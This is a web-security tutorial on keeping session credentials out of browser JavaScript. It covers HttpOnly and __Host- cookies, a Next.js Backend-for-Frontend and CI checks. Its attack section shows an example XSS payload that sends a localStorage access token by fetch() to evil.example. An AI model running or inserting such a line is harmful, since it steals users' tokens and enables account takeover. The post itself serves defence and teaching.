---
title: "Cookies, tokens and BFF: keeping credentials out of browser JavaScript"
date: 2026-12-31
summary: Why storing API tokens in localStorage widens the blast radius of XSS, how the five RFC 6265bis cookie attributes protect sessions, how a Backend-for-Frontend isolates browser JavaScript from API bearer tokens, and the real operational trade-offs.
series: web-security
order: 204
part: Browser and frontend
draft: false
---

**What you'll learn:** why storing session tokens in `localStorage` turns any XSS bug into offline account takeover, what the five production cookie attributes (including the `__Host-` prefix) enforce, how a Backend-for-Frontend (BFF) keeps API bearer tokens out of browser JavaScript, the real latency and scaling trade-offs, and how to verify this boundary in CI.

For opaque session tokens versus JSON Web Tokens (JWTs), see [Authentication: session vs JWT](/blog/authentication-session-vs-jwt). This article focuses on **where the browser stores credentials after sign-in** — aligning with OWASP Application Security Verification Standard (ASVS) V3 Session Management and the modern HTTP cookie specification (RFC 6265bis).

## Comparing browser credential storage choices

Every web app must decide where the browser keeps proof of sign-in. The four common choices fail very differently:

| Storage location | Readable by JS (`localStorage` / `document.cookie`) | Automatically sent by browser | Risk if an XSS bug or malicious npm script runs |
| --- | --- | --- | --- |
| `localStorage` / `sessionStorage` | **Yes** | No (JS attaches `Authorization` header) | Attacker steals raw token and replays it offline from anywhere until expiry |
| Regular cookie (no `HttpOnly`) | **Yes** | Yes | Same — attacker reads `document.cookie` and exfiltrates the raw token |
| In-memory JS variable | **Yes** (same runtime or patched `fetch`) | No | Lost on full refresh unless paired with an `HttpOnly` refresh cookie |
| `HttpOnly; Secure; SameSite=Lax` cookie (`__Host-`) | **No** | Yes | Attacker **cannot steal the raw token**; limited to actions inside the open tab |

### Attack mechanics of `localStorage` token theft

- **Who is targeted:** any signed-in user whose browser executes an [XSS](/blog/xss-from-first-principles) payload or a compromised third-party script.
- **How:** one line of injected JavaScript exfiltrates the bearer token:
  ```js
  fetch('https://evil.example/collect', {
    method: 'POST',
    body: JSON.stringify({ token: localStorage.getItem('access_token') }),
  });
  ```
- **Impact:** even after the victim closes the tab — and after your team patches the XSS bug — the attacker holds a valid `Authorization: Bearer ...` credential and can script bulk exports of `/api/invoices` or `/api/projects` offline until expiry (or indefinitely if a refresh token was also stored there).

With an `HttpOnly` cookie, XSS can still trigger `fetch('/api/projects')` *while the victim's tab is open* ("in-tab riding"), but the attacker can **never extract the raw session secret**, and server-side revocation cuts them off immediately.

## The five cookie attributes that matter in production

Compare a weak development cookie against a hardened RFC 6265bis production cookie:

```http
# BAD: readable by JS, sent over HTTP, vulnerable to CSRF and subdomain cookie tossing
Set-Cookie: session=eyJhbGciOiJIUzI1NiIs...; Path=/; Domain=.example.com

# GOOD: opaque, HttpOnly, HTTPS-only, SameSite-protected, and host-locked
Set-Cookie: __Host-session=k9X2pQ7mR4vN8wL1zB6cF3hJ5tY0dG2s; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=28800
```

Each attribute closes a distinct attack class:

1. **`HttpOnly`:** hides the cookie from `document.cookie` and JavaScript entirely.
2. **`Secure`:** transmits the cookie **only over HTTPS**, blocking passive sniffing on untrusted networks.
3. **`SameSite=Lax`:** withholds the cookie on cross-site `POST`, `PUT`, `PATCH`, and `DELETE` requests, forming Layer 1 of [CSRF defence](/blog/csrf-cors-and-samesite).
4. **`__Host-` prefix (RFC 6265bis):** browsers reject the cookie unless `Secure` is set, `Path=/`, and **no `Domain` attribute** is present — stopping a compromised sibling subdomain (`marketing.example.com`) from planting a forged `Domain=.example.com` cookie onto `app.example.com` (**cookie tossing**).
5. **Opaque, server-revokable value:** generate 256 random bits (`crypto.randomBytes(32)`), store only `SHA-256(token)` in Redis/PostgreSQL so a database read leak never exposes live sessions, rotate the session ID on sign-in or privilege escalation (preventing **session fixation**), and enforce idle/absolute expiration plus per-account session caps.

## How a Backend-for-Frontend (BFF) completes the boundary

When a standalone Single-Page Application (SPA) on `app.example.com` calls `api.example.com` directly, browser JavaScript usually has to attach `Authorization: Bearer ...`, forcing the token into JavaScript.

A **Backend-for-Frontend (BFF)** — such as Next.js App Router Route Handlers at `app.example.com/api/*` — removes that requirement:

![BFF keeping API bearer tokens out of browser JavaScript via HttpOnly cookies](diagram:bff-cookie-token-boundary)

### Concrete bad vs fixed client-to-API flow

```ts
// BAD: SPA reads bearer token from localStorage and calls api.example.com directly
const token = localStorage.getItem('api_token');
const res = await fetch('https://api.example.com/v1/invoices', {
  headers: { Authorization: `Bearer ${token}` },
});
```

```ts
// GOOD (Browser): same-origin call — no token in JS; browser attaches __Host-session cookie
const res = await fetch('/api/invoices', { credentials: 'same-origin' });

// GOOD (Next.js BFF Route Handler: app/api/invoices/route.ts)
import { cookies } from 'next/headers';
import { NextResponse } from 'next/server';
import { lookupSessionByHash } from '@/lib/session-store';

export async function GET() {
  const rawSession = (await cookies()).get('__Host-session')?.value;
  if (!rawSession) return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });

  const session = await lookupSessionByHash(rawSession);
  if (!session) return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });

  // BFF attaches internal bearer token and tenant context over private network
  const upstream = await fetch(`${process.env.INTERNAL_API_URL}/v1/invoices`, {
    headers: {
      Authorization: `Bearer ${session.internalApiToken}`,
      'X-Tenant-Id': session.tenantId,
    },
    cache: 'no-store',
  });

  return new NextResponse(await upstream.text(), {
    status: upstream.status,
    headers: { 'Content-Type': 'application/json', 'Cache-Control': 'private, no-store' },
  });
}
```

- Browser JavaScript **never sees** the upstream API bearer token or OAuth refresh token.
- The backend API stays reusable for non-browser callers (CLIs, webhooks, agents) authenticating with [API keys or OAuth 2.1](/blog/api-keys-and-oauth-2-1).
- Because browser traffic is **same-origin**, you do not need to open Cross-Origin Resource Sharing (CORS) on your API for the web app.

## Operational trade-offs: BFF vs direct SPA tokens

The IETF OAuth 2.0 for Browser-Based Applications Best Current Practice recommends the BFF pattern, but plan for its real operational costs:

- **Extra network hop:** every API call passes through the BFF. Co-locate BFF and API in the same region/VPC to keep overhead at 1–5 ms.
- **Large binary uploads:** never proxy 100 MB uploads through Node.js BFF memory. Authenticate via the BFF, return a short-lived presigned S3 upload URL, and upload directly to object storage.
- **Session store availability:** instant revocation requires a fast shared store (Redis or indexed PostgreSQL), so budget for high availability and sub-millisecond reads.
- **Horizontal scaling:** keep BFF instances stateless (no in-memory session maps) so they autoscale cleanly without sticky sessions.

## Watch out for CDN cache poisoning

Any HTML or JSON response that depends on `__Host-session` (rendering a user's email, `tenant_id`, or invoices) **must never be cached by a shared CDN**, or User B may receive User A's private data (**Web Cache Deception**). Set `Cache-Control: private, no-store` on authenticated responses, bypass CDN cache when `__Host-session` is present, and keep public cached pages 100% anonymous.

## Verifying cookie and BFF boundaries in CI

1. **Cookie attribute test (HTTP integration):** hit `POST /api/auth/login` and assert `Set-Cookie` starts with `__Host-session=` and includes `HttpOnly`, `Secure`, `SameSite=Lax`, `Path=/`, and no `Domain=`.
2. **Zero-credential-in-JS test (Playwright):** sign in, open `/projects`, and assert `document.cookie` omits the session cookie and `localStorage`/`sessionStorage` hold zero tokens or JWT-shaped strings (`eyJ...`).
3. **Cache and header boundary test:** request `/api/invoices` with a valid session cookie and assert `Cache-Control` contains `private` and `no-store`, with no upstream `Authorization` token leaked in responses.

> [!PRINCIPLE] Core principle
> Keep credentials out of browser JavaScript. An `HttpOnly`, `Secure`, `SameSite=Lax`, `__Host-` session cookie behind a Backend-for-Frontend does not prevent XSS on its own, but it stops offline token theft and cuts the blast radius dramatically when XSS happens.
